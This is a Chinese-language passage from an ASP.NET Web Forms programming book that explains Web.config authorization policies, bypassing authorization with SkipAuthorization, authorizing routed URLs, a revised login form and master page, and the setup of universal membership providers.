![image](img/sq.jpg) **注意**：将`cacheRolesInCookie`属性设置为`true`会导致`ASP.NET`将用户所属角色的详细信息缓存在 cookie 中。cookie 中包含的数据用于避免调用角色提供程序类，以期提高性能。我们在第 20 章中提出的评论和建议同样适用于缓存角色信息。这是一个我们很少使用的功能。

**创建策略**

授权策略使用`Web.config`文件中的`authorization`元素定义，并分为两个部分创建。第一部分称为*基线策略*，适用于整个应用程序。您可以在清单 25-12 中看到基线策略的示例——我们替换了上一节中较简单的策略。

***清单 25-12***. 在`Web.config`文件中定义基线授权策略

```
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <!-- other configuration elements omitted for brevity-->

      <authorization>
        <allow roles="users"/>
        <deny users="*"/>
      </authorization>

    </system.web>
  </configuration>
```

`authorization`元素被添加到`Web.config`文件的`system.web`节中，并包含一个或多个`allow`和`deny`元素。`allow`元素允许一组用户访问，`deny`元素则阻止访问。`allow`和`deny`元素定义了相同的属性集，我们在表 25-6 中进行了描述。

表 25-6. `roleManager`配置属性定义的属性

| 名称 | 描述 |
| --- | --- |
| `users` | 指定`add`或`deny`元素适用的一个或多个用户。您可以通过逗号分隔名称来指定多个用户，使用星号（`*`）指定所有用户，或使用问号（`?`）指定所有未经身份验证的用户。 |
| `roles` | 指定`add`或`deny`元素适用的一个或多个角色。多个角色用逗号分隔。 |
| `verbs` | 将`add`或`deny`元素的效果限制为一个或多个 HTTP 谓词。如果省略此属性，则该元素将适用于所有谓词。 |

授权是通过按定义顺序评估`add`和`deny`元素来执行的，直到找到匹配项。匹配意味着 HTTP 方法匹配`verbs`属性的某个值，并且用户属于`roles`属性指定的某个角色，由`users`属性显式命名，或与`users`属性通配符（`*`和`?`字符）匹配。您可以通过同时定义`users`和`roles`属性来增加针对单个`add`或`deny`元素的匹配范围，然后通过添加`verbs`属性来缩小范围。与`allow`元素匹配将授予对所请求 Web 窗体的访问权限，但与`deny`元素匹配会将浏览器重定向到身份验证 Web 窗体。

![image](img/sq.jpg) **警告**：如果没有`deny`元素匹配，则请求被授权。您应该始终定义一个适用于所有用户或所有未经身份验证用户的回退`deny`元素，正如我们在清单 25-12 中所做的那样。

我们在清单 25-12 中定义的策略中的`add`元素允许`users`角色中的用户访问应用程序中的所有 Web 窗体。`deny`元素是我们的回退，其效果是阻止不属于`users`角色的用户（包括未经身份验证的用户）访问。（我们在清单 25-8 中创建的策略中的单个`deny`元素阻止了对未经身份验证请求的访问。）

![image](img/sq.jpg) **提示**：您不必显式授予对`forms.loginUrl`属性指定的 Web 窗体的访问权限。未经身份验证的请求会自动获得授权。

**创建特定于位置的授权策略**

我们在上一节中创建的基线策略为整个应用程序设置了授权。这对于所有 Web 窗体都可以以相同方式处理的简单应用程序来说已经足够，但对于更复杂的项目，我们需要更精细的控制。

我们可以通过创建特定于位置的策略来覆盖基线策略。顾名思义，这些策略仅适用于应用程序的某一部分。在清单 25-13 中，您可以看到我们如何向`Web.config`文件添加了一个特定于位置的策略。

***清单 25-13***. 在`Web.config`文件中创建特定于位置的授权策略

```
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <!-- other configuration elements omitted for brevity-->

      <authorization>
        <allow roles="users"/>
        <deny users="*"/>
      </authorization>

    </system.web>

  <location path="Admin">
    <system.web>
      <authorization>
        <allow roles="admins"/>
        <deny users="*"/>
      </authorization>
    </system.web>
  </location>

  </configuration>
```

`location`元素允许我们创建`Web.config`文件的一个独立节，该节适用于应用程序的特定区域，由`path`属性指定。`location`元素定义在`configuration`元素内，并包含一组完整的元素，这些元素最终导向`allow`和`deny`元素。

![image](img/sq.jpg) **警告**：如果没有特定于位置的`add`和`deny`元素匹配请求，则应用基线策略。



因此，你应始终在特定位置的策略中添加一个后备的 `deny` 元素，以防止访问范围超出预期。我们有时会看到一些项目试图利用 `ASP.NET` 回退到基线策略的方式，但结果往往不尽如人意，导致授权了过多用户。授权策略可能很复杂，你应该避免任何让理解意图变得更困难的做法。

在清单 25-13 中，我们将 `path` 属性设置为 `Admin`，这意味着我们的特定位置策略适用于对 `Admin` 文件夹中任何 Web Form 的请求。我们的 `allow` 元素授予 `admins` 角色中的用户访问权限，而 `deny` 元素则阻止任何其他用户的访问。

我们实现的效果是，特定位置策略应用于 `Admin` 文件夹，而基线策略则应用于其他所有地方。`Web.config` 文件可以根据需要包含任意数量的 `location` 元素，以表达你所需的授权策略。

![image](img/sq.jpg) **提示** 当存在多个 `location` 元素时，最具体的 `path` 值会首先被评估。你可以在本章后面的“绕过授权”部分看到一个示例。

要查看新策略的效果，请启动应用程序，并使用用户名 `Joe` 和密码 `secret` 进行身份验证。用户 `Joe` 属于 `users` 角色，因此可以访问 `Default.aspx` Web Form。但是，如果你请求 `Admin/Restricted.aspx` Web Form，你将被重定向到 `/Account/Login.aspx`，因为 Joe 不属于 `admins` 角色。

### 创建特定位置的 Web.config 文件

使用 `location` 元素的替代方案是在项目文件夹中创建新的配置文件，并用它们来定义授权策略。为了演示其工作原理，我们使用 Visual Studio 的“Web 配置文件”项模板在 `Admin` 文件夹中添加了一个名为 `Web.config` 的新文件。你可以在清单 25-14 中看到该文件的内容。

**清单 25-14**。`Admin/Web.config` 文件的内容

```
<?xml version="1.0"?>
<configuration>
    <system.web>
      <authorization>
        <allow users="Joe" roles="admins"/>
        <deny users="*"/>
      </authorization>
    </system.web>
</configuration>
```

特定位置的 `Web.config` 文件包含授权策略的完整配置元素集。在此例中，我们定义了一个 `allow` 元素，授予用户 `Joe` 以及 `admins` 角色中的用户访问权限。

如果 `ASP.NET` 无法匹配特定位置 `Web.config` 文件中的任何元素，它会在主 `Web.config` 文件中查找 `location` 元素。如果不存在 `location` 元素，或者存在 `location` 元素但其包含的 `allow` 和 `deny` 元素与请求不匹配，则会应用基线策略。因此，我们在清单中定义了一个 `deny` 元素，以防止应用授权策略的其他部分。我们新 `Web.config` 文件的效果是，我们扩大了对 `Admin` 文件夹的访问权限，将 Joe 也包括在内。你可以通过启动应用程序、进行身份验证并请求 `/Admin/Restricted.aspx` Web Form 来验证这一点。

![image](img/sq.jpg) **注意** 我们倾向于在项目中只保留一个 `Web.config` 文件，并在一个地方定义我们的授权策略。这属于个人偏好问题，但我们发现，当策略的所有部分都定义在一起时，更容易弄清楚发生了什么，也更容易理解更改可能带来的影响。

### 绕过授权

在大型项目中执行授权可能是一项复杂的操作，需要评估许多不同的策略片段。

对于你确信不会对应用程序构成风险的请求，你可以使用模块来绕过授权过程。在清单 25-15 中，你可以看到我们添加到项目中并用于定义模块的 `AuthModule.cs` 类文件的内容。（我们在第 14 章中向你展示了模块的工作原理以及它们如何融入 `ASP.NET` 的请求处理过程。）

**清单 25-15**。`AuthModule.cs` 文件的内容

```
using System.Web;

namespace ManagingUsers {
    public class AuthModule : IHttpModule {
        
        public void Init(HttpApplication app) {
            app.PostAuthenticateRequest += (src, args) => {
                if (app.Request.Path == "/Admin/Open.aspx") {
                    app.Context.SkipAuthorization = true;
                }
            };
        }

        public void Dispose() {
            // 不做任何操作
        }
    }
}
```

我们主要将此技术用于调试，因为它能让我们轻松确定问题是否由授权策略错误引起。总的来说，我们通常认为这是一种高风险技术（我们对任何与安全相关的事情都非常保守），并且我们总是先尝试简化授权策略，然后再应用它。

![image](img/sq.jpg) **警告** 你应该谨慎使用此技术，因为其本质是绕过应用程序的授权策略。

该模块处理 `PostAuthenticateRequest` 事件，并查找针对 `/Admin/Open.aspx` 路径的请求。对于这些请求，它通过将 `HttpContext.SkipAuthorization` 属性设置为 `true` 来绕过授权过程。

除了需要谨慎（和彻底测试）之外，关于使用 `SkipAuthorization` 属性还有几点需要注意。首先，要禁用授权过程，你必须在发出 `AuthorizeRequest` 之前设置一个值。这意味着 `PostAuthenticateRequest` 事件是你最后的机会。（由于请求身份验证已执行，这让你有机会查看请求是否已通过身份验证，如果是，则获取用户的详细信息。）

第二点需要注意的是，设置该属性并不能保证授权策略不会被应用，因为其他模块可以更改该值。这意味着，明智的做法是定义一个授权策略，该策略授予与绕过授权策略相同的访问权限，并将 `SkipAuthorization` 属性视为可能不会被应用的优化措施。在清单 25-16 中，你可以看到我们如何在 `Web.config` 文件中注册该模块并定义相应的授权策略。

**清单 25-16**。在 `Web.config` 文件中注册模块并定义授权策略

```
<?xml version="1.0"?>

<configuration>
    
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <!-- 为简洁起见，省略了其他配置元素 -->

      <authorization>
        <allow roles="users"/>
        <deny users="*"/>
      </authorization>
      
    </system.web>

  <system.webServer>
    <modules>
      <add name="auth" type="ManagingUsers.AuthModule"/>
    </modules>
  </system.webServer>
  
  <location path="Admin">
    <system.web>
      <authorization>
        <allow roles="admins"/>
        <deny users="*"/>
      </authorization>
    </system.web>
  </location>
  
  <location path="Admin/Open.aspx">
    <system.web>
      <authorization>
        <allow users="*"/>
      </authorization>
    </system.web>
  </location>

</configuration>
```

我们定义的 `location` 元素授予所有用户对 `/Admin/Open.aspx` Web Form 的访问权限。




正如我们在本章前面所解释的，`location`元素是根据其`path`属性的特异性来评估的，这意味着我们新的`location`元素会覆盖`/Admin/Open.aspx`请求的现有元素（以及`Admin`文件夹中的`Web.config`文件）。本示例的最后一步是创建`/Admin/Open.aspx`Web Form，以便测试我们创建的效果。我们只需要 Web Form 的一个简单响应，您可以在清单 25-17 中看到我们创建的文件内容。

**清单 25-17**。`/Admin/Open.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Open.aspx.cs" Inherits="ManagingUsers.Admin.Open" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
    <title></title>
</head>
<body>
    <p>This is /Admin/Open.aspx</p>
</body>
</html>
```

要查看模块的效果，请启动应用程序并在未进行身份验证的情况下请求`/Admin/Open.aspx`URL。您将看到 Web Form 生成的响应。如果您禁用该模块并执行相同的测试，您将看到相同的结果。

### 授权路由 URL

只要在创建路由时采取一些基本预防措施，授权访问通过路由功能创建的 URL 就很简单。在清单 25-18 中，您可以看到我们向`/App_Start/RouteConfig.cs`文件添加了两个简单的路由。

**清单 25-18**。在`/App_Start/RouteConfig.cs`文件中定义路由

```
using System.Web.Routing;

namespace ManagingUsers {
    public class RouteConfig {
        public static void RegisterRoutes(RouteCollection routes) {
            routes.MapPageRoute(null, "", "~/Default.aspx", true);
            routes.MapPageRoute(null, "restricted", "~/Admin/Restricted.aspx", true);
        }
    }
}
```

使用`MapPageRoute`方法是我们之前在第 23 章和第 24 章中向您展示的创建路由的技术之一。这些路由的不同之处在于我们将`checkAccess`参数设置为`true`：

```
...
routes.MapPageRoute(null, "restricted", "~/Admin/Restricted.aspx",true);
...
```

所有可用于创建路由的不同方法版本都有一个与此参数等效的参数，对于大多数项目，您应该将其设置为`true`，正如我们在清单 25-18 中所做的那样。

当`checkAccess`参数为`true`时，授权系统将首先查找适用于路由 URL（在本例中为`/restricted`）的授权策略，如果策略定义的`allow`或`deny`元素都不匹配该请求，则会检查路由目标 Web Form 的授权。如果`checkAccess`参数为`false`，并且没有匹配的路由特定策略元素，则开始标准的回退搜索，最终应用基线策略。

我们建议您将`checkAccess`参数设置为`true`，并在定义授权策略时忽略路由 URL——只需专注于 Web Form。这种方法减少了您创建授权漏洞并意外暴露 Web Form 的机会。在所有与安全相关的问题上，越简单越好。专注于 Web Form 将创建尽可能简单的策略。（即使我们使用第 23 章中描述的技术禁用了对 ASPX 文件扩展名的请求，我们也会这样做。）

![image](img/sq.jpg) **提示** 如果您的应用程序不使用授权（如第 23 章和第 24 章中的示例项目），则无需将`checkAccess`参数设置为`true`。

如果您决定为路由 URL 定义策略，则使用`location`元素，就像我们本章前面为 Web Form 展示的那样。在清单 25-19 中，您可以看到我们在`Web.config`文件中为`/restricted`URL 定义了一个身份验证策略。（您不能为此使用迷你`Web.config`文件技术，因为路由 URL 不与项目中的任何特定文件夹关联。）

**清单 25-19**。在`Web.config`文件中为`/restricted`路由 URL 定义授权策略

```
<?xml version="1.0"?>

<configuration>
  <!-- other configuration elements omitted for brevity -->
  <location path="Admin/Open.aspx">
    <system.web>
      <authorization>
        <allow users="*"/>
      </authorization>
    </system.web>
 </location>

  <location path="restricted">
    <system.web>
      <authorization>
        <allow roles="admins"/>
        <deny users="*"/>
      </authorization>
    </system.web>
 </location>
</configuration>
```

需要注意的一点是不一致的授权策略——这很容易创建。在清单 25-19 中，我们为`/restricted`URL 定义的策略比`/Admin/Web.config`文件指定的策略更严格。这意味着 Joe 如果请求`/Admin/Restricted.aspx`，他可以访问该 Web Form，但当他使用`/restricted`URL 时，他被拒绝访问相同的功能。保持所有指向 Web Form 的 URL 的策略同步以避免此类问题非常重要。最坏的情况下，它只会造成混乱；最坏的情况下，它会以您意想不到的方式暴露 Web Form。

### 综合应用

我们将通过将技术重新应用于示例项目来结束本章，以创建更符合您在真实项目中处理身份验证和授权方式的内容。

#### 重建身份验证 Web Form

我们的身份验证 Web Form 有点奇怪，因为我们创建它是为了对请求进行身份验证*和*取消身份验证，这是真实应用程序不需要的。在清单 25-20 中，您可以看到我们如何更新了`/Account/Login.aspx`Web Form 中的标记，以向用户呈现更标准（且有用）的体验。

**清单 25-20**。重新设计`/Account/Login.aspx`文件中的标记

```
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Login.aspx.cs" Inherits="ManagingUsers.Account.Login" %>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
    <title></title>
    <style>
        div.details { margin-bottom: 20px; }
        div { margin-top: 5px; }
        label { width: 90px; display: inline-block; }
        button {margin: 10px 10px 0 0;}
        span.error { color: red; border: solid double red; visibility: collapse;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <span id="message" class="error" runat="server">
            Incorrect username or password. Please try again.
        </span>
        <div><label>User:</label><input name="user"/></div>
        <div><label>Password:</label><input type="password" name="pass"/></div>
        <div>
            <button name="action" value="login" type="submit">Log In</button>
        </div>
    </form>
</body>
</html>
```

我们移除了`Log Out`按钮和显示身份验证详细信息的代码块。我们还添加了一个默认隐藏的错误消息，但如果用户提供了错误的凭据，我们将显示该消息。在清单 25-21 中，您可以看到我们如何更新了代码隐藏类。

**清单 25-21**。重新设计`/Account/Login.aspx.cs`文件中的代码

```
using System;
using System.Web.Security;

namespace ManagingUsers.
```



```csharp
Account {
    public partial class Login : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                string user = Request["user"];
                string pass = Request["pass"];
                string action = Request["action"];
                if (action == "login" && user == "Joe" && pass == "secret") {
                    FormsAuthentication.RedirectFromLoginPage(user, false);
                } else {
                    message.Style["visibility"] = "visible";
                }
            }
            if (Request.IsAuthenticated) {
                Response.StatusCode = 403;
                Response.SuppressContent = true;
                Context.ApplicationInstance.CompleteRequest();
            }
        }
    }
}
```

我们已经移除了支持代码片段的方法，并更改了处理身份验证本身的方式。当用户提供有效凭据（仍然是静态用户名 `Joe` 和密码 `secret`，但我们将在第 25 章中对此进行改进）时，我们调用 `FormsAuthentication.RedirectFromLoginPage` 方法来创建 Cookie 并执行重定向，成功的身份验证保持不变。如果用户提供了错误的凭据，我们会更改标记中错误消息 `span` 元素的 CSS 样式，使其可见。

如果收到的请求不是回发但已经过身份验证，我们会将状态码设置为 `403` 并终止该请求。我们将此视为用户请求了其无权使用的 Web 窗体的信号。在这种情况下，提示用户输入凭据毫无意义，因为用户已经提供了凭据。状态码 `403` 表示“禁止”，并表明身份验证无法解决此问题。（这与代码 `401` 不同，后者表示授权可能允许访问。）我们将 `HttpResponse.SuppressContent` 属性设置为 `true`，以便发送回浏览器的响应不包含 `input` 元素和 Web 窗体中定义的其他 HTML。

### 添加母版页

我们的下一个更改是定义一个母版页，使用户能够简单快速地退出应用程序。我们使用 `Master Page` 项模板创建了一个名为 `Auth.Master` 的新文件，其内容见清单 25-22。

***清单 25-22***。`Auth.Master` 文件的内容

```aspx-csharp
<%@ Master Language="C#" AutoEventWireup="true"
    CodeBehind="Auth.master.cs" Inherits="ManagingUsers.Auth" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div.auth {text-align: right;}
        div.auth > * { margin-left: 5px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div class="auth">
            <span id="authGreeting" runat="server"><%: GetGreeting() %></span>
            <button id="authAction" name="authAction" value="auth"
                type="submit" runat="server">Log In</button>
        </div>
        <div>
            <asp:ContentPlaceHolder ID="bodyContent" runat="server">
            </asp:ContentPlaceHolder>
        </div>
    </form>
</body>
</html>
```

我们在第 12 章中解释了母版页的工作原理。在此示例中，我们定义了一个内容占位符，供 Web 窗体将内容插入到 HTML 响应的正文中。重要的部分是分配给 `auth` CSS 类的 `div` 元素。我们用它来向用户显示一条消息，以及为经过身份验证的请求显示一个 `Log Out` 按钮，为未经身份验证的请求显示一个 `Log In` 按钮。您可以在清单 25-23 中看到我们如何控制母版页输出，该清单显示了 `Auth.Master.cs` 代码隐藏文件的内容。

***清单 25-23***。`Auth.Master.cs` 代码隐藏文件的内容

```csharp
using System;
using System.Web.Security;

namespace ManagingUsers {
    public partial class Auth : System.Web.UI.MasterPage {
        protected void Page_Load(object src, EventArgs args) {
            if (!IsPostBack) {
                if (Request.IsAuthenticated) {
                    authAction.InnerText = "Log Out";
                } else {
                    authGreeting.Visible = false;
                    authAction.InnerText = "Log In";
                }
            } else if (IsPostBack && Request["authAction"] == "auth") {
                if (Request.IsAuthenticated) {
                    FormsAuthentication.SignOut();
                    Response.Redirect(Request.Path);
                } else {
                    FormsAuthentication.RedirectToLoginPage();
                }
            }
        }

        protected string GetGreeting() {
            return String.Format("Hello, {0}!", Context.User.Identity.Name);
        }
    }
}
```

对于非回发请求，我们切换问候消息的可见性并管理 `button` 元素显示的文本。对于回发请求，我们检查是否单击了母版页的 `button`，然后将用户引导至登录页面（使用 `FormsAuthentication.RedirectToLoginPage` 方法，如表 25-2 所述），或通过调用 `FormsAuthentication.SignOut()` 方法将用户注销。我们将浏览器重定向到当前页面，以便立即生效退出登录。如果当前 Web 窗体不需要授权，则只会更新母版页内容。如果 Web 窗体确实需要授权，则 `ASP.NET` 会自动将浏览器重定向到登录页面。

### 将母版页应用于 Web 窗体

我们已将母版页应用于示例应用程序中的每个 Web 窗体。在清单 25-24 中，您可以看到 `Default.aspx` 文件的修订版本。

***清单 25-24***。将 `Auth.Master` 母版页应用于 `Default.aspx` Web 窗体文件

```aspx-csharp
<%@ Page Language="C#" AutoEventWireup="true" MasterPageFile="∼/Auth.Master"
    CodeBehind="Default.aspx.cs" Inherits="ManagingUsers.Default" %>

<asp:Content ContentPlaceHolderID="bodyContent" runat="server">
        <p>This is Default.aspx</p>
</asp:Content>
```

在清单 25-25 中，您可以看到 `/Admin/Restricted.aspx` Web 窗体的修订版本。

***清单 25-25***。将 `Auth.Master` 母版页应用于 `/Admin/Restricted.aspx` Web 窗体文件

```aspx-csharp
<%@ Page Language="C#" AutoEventWireup="true" MasterPageFile="∼/Auth.Master"
    CodeBehind="Restricted.aspx.cs" Inherits="ManagingUsers.Admin.Restricted" %>

<asp:Content ContentPlaceHolderID="bodyContent" runat="server">
    <p>This is /Admin/Restricted.aspx</p>
</asp:Content>
```

在清单 25-26 中，您可以看到我们对 `/Admin/Open.aspx` Web 窗体所做的修订。

***清单 25-26***。将 `Auth.Master` 母版页应用于 `/Admin/Open.aspx` Web 窗体文件

```aspx-csharp
<%@ Page Language="C#" AutoEventWireup="true" MasterPageFile="∼/Auth.Master"
    CodeBehind="Open.aspx.cs" Inherits="ManagingUsers.Admin.Open" %>

<asp:Content ContentPlaceHolderID="bodyContent" runat="server">
    <p>This is /Admin/Open.aspx</p>
</asp:Content>
```

### 测试修订后的授权和身份验证

剩下的就是测试我们所做的修订。最简单的方法是启动应用程序并导航到 `/Admin/Open.aspx` Web 窗体。此 Web 窗体的授权策略允许无限制访问，这使得操作变得容易。



您会看到浏览器窗口右上角有一个`Log In`按钮。点击该按钮，使用密码`secret`以`Joe`身份进行身份验证。您将被重定向到`/Admin/Open.aspx`文件，该页面会显示用户名和一个`Log Out`按钮。点击该按钮将使您退出应用程序并重新加载`/Admin/Open.aspx`文件。我们在图 25-3 中展示了这一流程。

![9781430242543_Fig25-03.jpg](img/9781430242543_Fig25-03.jpg)

图 25-3. 测试修订后的身份验证和授权实现

### 总结

在本章中，我们向您介绍了`ASP.NET`提供的用于对用户进行身份验证以及授权访问应用程序中 Web 窗体的机制。我们解释了表单身份验证如何使用 Cookie 来识别已通过身份验证的请求，以及如何利用这些 Cookie 中的信息来确定给定用户有权访问应用程序的哪些部分——无论是直接访问还是通过角色分配。我们展示了如何创建授权策略，并说明了如何绕过授权（需谨慎操作）以及如何将授权应用于路由 URL。最后，我们将所展示的技术重新组合成一个简单但实用的授权和身份验证实现。

本章中的所有示例均使用了静态定义的数据。这使我们能够专注于单个技术和特性，但这并非实际项目的运作方式。在下一章中，我们将向您展示如何将用户和角色数据存储在数据库中，以及如何使用这些数据来管理用户。

## 第 26 章

![image](img/frontdot.jpg)

## 成员资格

在第 25 章中，我们展示了如何使用在代码中静态定义的数据来执行身份验证和授权。这使我们能够专注于 ASP.NET 特性，但在实际应用中并不实用，因为这意味着每次用户账户发生变化时都需要部署新版本。在本章中，我们将向您展示如何使用*成员资格*功能，该功能允许您将用户和角色数据存储在 SQL 数据库中，并提供一组类来帮助管理这些数据。我们将展示如何安装和配置成员资格，并构建大多数 Web 应用程序所需的通用功能。

### 准备示例项目

在本章中，我们将继续使用在第 25 章中创建的`ManagingUsers`项目。为准备本章的技术内容，我们将从`Web.config`文件中移除一些元素，包括特定位置的授权策略和静态角色提供程序注册。您可以在清单 26-1 中看到简化后的`Web.config`文件。

***清单 26-1***. Web.config 文件的内容

```
<?xml version="1.0"?>
<configuration>
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
    <authentication mode="Forms">
      <forms timeout="120" loginUrl="/Account/Login.aspx" defaultUrl="/Default.aspx">
      </forms>
    </authentication>
    <authorization>
      <allow roles="users"/>
      <deny users="*"/>
    </authorization>
  </system.web>
  <system.webServer>
    <modules>
      <add name="auth" type="ManagingUsers.AuthModule"/>
    </modules>
  </system.webServer>
  <location path="Account">
    <system.web>
      <authorization>
        <allow users="*"/>
      </authorization>
    </system.web>
  </location>
</configuration>
```

我们保留了基线授权策略和表单身份验证的配置。同时，我们也保留了针对`/Admin/Open.aspx` Web 窗体请求跳过授权的模块注册。

我们将在`Account`文件夹中创建一些 Web 窗体，这些窗体需要可供未经身份验证的用户访问，因此我们添加了一个`location`元素，其中包含一个授权策略，该策略带有一个匹配所有用户的`allow`元素。

在第 25 章中，我们在`Admin`文件夹中创建了第二个`Web.config`文件。我们对其定义的认证策略进行了调整，移除了用户 Joe 的特殊访问权限。您可以在清单 26-2 中看到修订后的`/Admin/Web.config`文件。

***清单 26-2***. /Admin/Web.config 文件的内容

```
<?xml version="1.0"?>
<configuration>
  <system.web>
    <authorization>
      <allow roles="admins"/>
      <deny users="*"/>
    </authorization>
  </system.web>
</configuration>
```

### 向应用程序添加成员资格

ASP.NET 成员资格功能由三部分组成。第一部分是一组用于执行常见用户管理任务（身份验证、角色管理、注册、密码恢复等）的类。第二部分是一组可用于创建*存储提供程序*的基类——这些允许您选择成员资格管理的数据的存储方式。最后一部分是一组*集成提供程序*类，它们将成员资格连接到 ASP.NET Framework 的其他部分——如第 18 章所述的角色、会话和配置文件数据的提供程序。

#### 安装通用提供程序

ASP.NET 附带用于处理成员资格 SQL 数据库的内置存储和集成提供程序类。这些类依赖于我们在第 18 章中为设置用户配置文件数据而创建的数据库。这个数据库可以工作，但它使用了仅受 SQL Server 支持的功能。最近，微软发布了一个包含*通用提供程序*的 NuGet 包，这些提供程序使用更简单的数据库架构，并将支持的数据库范围扩展到其他微软产品。最有趣的补充是能够将成员资格数据存储在由 Azure 云服务托管的数据库上。

通用提供程序还会动态创建数据库架构，这意味着我们无需使用命令行工具来进行设置。这在将应用程序部署到像 Azure Web Services 这样的云服务时非常有用，我们在第 10 章中演示了这一点。

![image](img/sq.jpg) **提示** 通用提供程序的命名并不恰当，因为它们支持的产品都来自微软。幸运的是，几乎所有主流数据库都有相应的提供程序，从 Oracle 和 DB2 等商业巨头到 MySQL 和 SQLite 等流行的开源产品。快速进行网络搜索即可找到可用提供程序的详细信息及其使用说明。

要安装通用提供程序，请从 Visual Studio 的`Project`菜单中选择`Manage NuGet Packages`，然后在左侧面板中选择`Online`。我们需要两个包：

*   `Microsoft.AspNet.Providers.Core`
*   `Microsoft.AspNet.Providers.LocalDb`

第一个包包含支持 SQL Server、Azure 和其他微软数据库的提供程序，第二个包增加了对`LocalDB`功能的支持。第二个包依赖于第一个包，因此您可以安装`LocalDB`支持，NuGet 会自动下载并安装核心包。

您可能更倾向于使用内置提供程序。在表 26-1 中，我们列出了本章将使用的通用提供程序类及其对应的内置提供程序。您只需将通用类替换为对应的内置类，并按照第 18 章中概述的流程在首次使用前创建数据库即可。

[表 26-1.](#9781430242543_Ch26.



### 映射通用提供程序和内置 SQL 提供程序

| 通用提供程序类 | 内置 SQL 提供程序类 |
| --- | --- |
| `System.Web.Providers.DefaultMembershipProvider` | `System.Web.Security.SqlMembershipProvider` |
| `System.Web.Providers.DefaultProfileProvider` | `System.Web.Profile.SqlProfileProvider` |
| `System.Web.Providers.DefaultRoleProvider` | `System.Web.Security.SqlRoleProvider` |
| `System.Web.Providers.DefaultSessionStateProvider` | 不需要。（详见第 18 章。） |

### 为成员资格配置应用程序

当 NuGet 安装通用提供程序时，`Web.config` 文件会被更新，以包含不同成员资格提供程序的配置元素，如清单 26-3 所示。我们整理了 `Web.config` 文件，使其更易于阅读，并与其他示例中使用的结构保持一致。

**清单 26-3.** 在 `Web.config` 文件中设置成员资格

```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <connectionStrings>
    <add name="DefaultConnection" providerName="System.Data.SqlClient"
         connectionString="Data Source=(localdb)\v11.0;Initial
             Catalog=Membership;Integrated Security=True" />
  </connectionStrings>

  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
    
    <authentication mode="Forms">
      <forms timeout="120" loginUrl="/Account/Login.aspx" defaultUrl="/Default.aspx">
      </forms>
    </authentication>
    
    <authorization>
      <allow roles="users" />
      <deny users="*" />
    </authorization>
    
    <profile defaultProvider="DefaultProfileProvider">
      <providers>
        <add name="DefaultProfileProvider"
             type="System.Web.Providers.DefaultProfileProvider"
             connectionStringName="DefaultConnection" applicationName="/" />
      </providers>
    </profile>
    
    <membership defaultProvider="DefaultMembershipProvider">
      <providers>
        <add name="DefaultMembershipProvider"
             type="System.Web.Providers.DefaultMembershipProvider"
             connectionStringName="DefaultConnection"
             enablePasswordRetrieval="false" enablePasswordReset="true"
             requiresQuestionAndAnswer="false" requiresUniqueEmail="false"
             maxInvalidPasswordAttempts="5" minRequiredPasswordLength="6"
             minRequiredNonalphanumericCharacters="0" passwordAttemptWindow="10"
             applicationName="/" />
      </providers>
    </membership>
    
    <roleManager defaultProvider="DefaultRoleProvider">
      <providers>
        <add name="DefaultRoleProvider" type="System.Web.Providers.DefaultRoleProvider"
             connectionStringName="DefaultConnection" applicationName="/" />
      </providers>
    </roleManager>
    
    <sessionState mode="InProc" customProvider="DefaultSessionProvider">
      <providers>
        <add name="DefaultSessionProvider"
             type="System.Web.Providers.DefaultSessionStateProvider"
             connectionStringName="DefaultConnection" />
      </providers>
    </sessionState>
  </system.web>
  
  <system.webServer>
    <modules>
      <add name="auth" type="ManagingUsers.AuthModule" />
    </modules>
  </system.webServer>
  
  <location path="Account">
    <system.web>
      <authorization>
        <allow users="*" />
      </authorization>
    </system.web>
  </location>
</configuration>
```

我们现有的所有配置元素都得以保留。要完成配置，我们只需设置数据库连接字符串的详细信息：

```xml
...
<connectionStrings>
  <add name="DefaultConnection" providerName="System.Data.SqlClient"
    connectionString="Data Source=(localdb)\v11.0;Initial
        Catalog=Membership;Integrated Security=True" />
</connectionStrings>
...
```

在使用成员资格之前，我们无需创建数据库，因此无需从 Visual Studio 的 `Database Explorer` 窗口中获取连接字符串。相反，我们只需使用与第 18 章中演示的相同的 LocalDB 连接字符串格式，并将 `Initial Catalog` 属性的值更改为 `Membership`。

![image](img/sq.jpg) **注意** 我们必须拆分 `connectionStrings/add` 元素上 `connectionString` 属性的值，以便使清单适合页面，但在 `Web.config` 文件中，这必须位于一行内。

我们已经在第 18 章和第 25 章中描述了会话、配置文件和角色数据的配置元素。这些元素已自动设置为使用成员资格集成提供程序类。在本章中，我们关注的是由 `membership` 元素和 `membership/provider/add` 元素定义的属性，后者用于配置通用存储提供程序。`membership` 元素定义了三个配置属性，我们在表 26-2 中进行了描述。

**表 26-2.** 成员资格配置元素定义的属性

| 名称 | 描述 |
| --- | --- |
| `defaultProvider` | 默认用于获取成员资格数据的存储提供程序的名称。我们将其设置为 `membership`，这对应于用于注册 `SqlMembershipProvider` 类的 `providers/add` 元素的 name 属性的值。 |
| `hashAlgorithmType` | 指定用于在成员资格数据库中存储密码的哈希算法。默认值为 `SHA1`，通用提供程序会应用该算法 1,000 次。内置提供程序不会重复应用哈希算法，这使得破解密码更简单（尽管即使迭代 1,000 次也只是减缓了破解过程）。你可以在 `http://msdn.microsoft.com/en-us/library/system.security.cryptography.cryptoconfig(v=vs.100).aspx` 获取可用算法列表。除非你熟悉加密哈希，否则不要更改此值。 |
